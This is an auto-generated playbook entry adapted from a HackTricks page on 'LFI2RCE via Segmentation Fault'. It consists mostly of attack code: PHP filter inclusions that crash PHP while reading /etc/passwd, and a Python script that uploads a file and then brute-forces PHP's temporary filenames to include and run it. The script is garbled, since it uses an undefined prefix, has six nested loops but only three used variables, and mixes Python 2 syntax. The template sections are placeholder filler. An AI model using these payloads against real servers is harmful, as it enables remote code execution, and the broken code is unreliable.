# LFI2RCE via Segmentation Fault

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-AF6C7CE47BCD2CFD`
> Repository: shishirsub10/hacktricks
> Original path: pentesting-web/file-inclusion/lfi2rce-via-segmentation-fault.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/pentesting-web/file-inclusion/lfi2rce-via-segmentation-fault.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `lfi`
**Platform:** Unknown
**Difficulty:** 

## Description

Public write-up for LFI2RCE via Segmentation Fault.

## Concept

Public write-up for LFI2RCE via Segmentation Fault.

## Objective

Reproduce the documented solution for LFI2RCE via Segmentation Fault and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2

## Tools

python, file, docker

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```php
// PHP 7.0
include("php://filter/string.strip_tags/resource=/etc/passwd");

// PHP 7.2
include("php://filter/convert.quoted-printable-encode/resource=data://,%bfAAAAAAAAAAAAAAAAAAAAAAA%ff%ff%ff%ff%ff%ff%ff%ffAAAAAAAAAAAAAAAAAAAAAAAA");
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```python
# upload file with segmentation fault
import requests
url = "http://localhost:8008/index.php?i=php://filter/string.strip_tags/resource=/etc/passwd"
files = {'file': open('la.php','rb')}
response = requests.post(url, files=files)

# Search for the file (improve this with threads)
import requests
import string
import threading

charset = string.ascii_letters + string.digits

host = "127.0.0.1"
port = 80
base_url = "http://%s:%d" % (host, port)

def bruteforce(charset):
    for i in charset:
        for j in charset:
            for k in charset:
                for l in charset:
                    for m in charset:
                        for n in charset:
                            filename = prefix + i + j + k
                            url = "%s/index.php?i=/tmp/php%s" % (base_url, filename)
                            print url
                            response = requests.get(url)
                            if 'spyd3r' in response.content:
                                print "[+] Include success!"
                                return True

def main():
    bruteforce(charset)

if __name__ == "__main__":
    main()
```

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `pentesting-web/file-inclusion/lfi2rce-via-segmentation-fault.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/pentesting-web/file-inclusion/lfi2rce-via-segmentation-fault.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
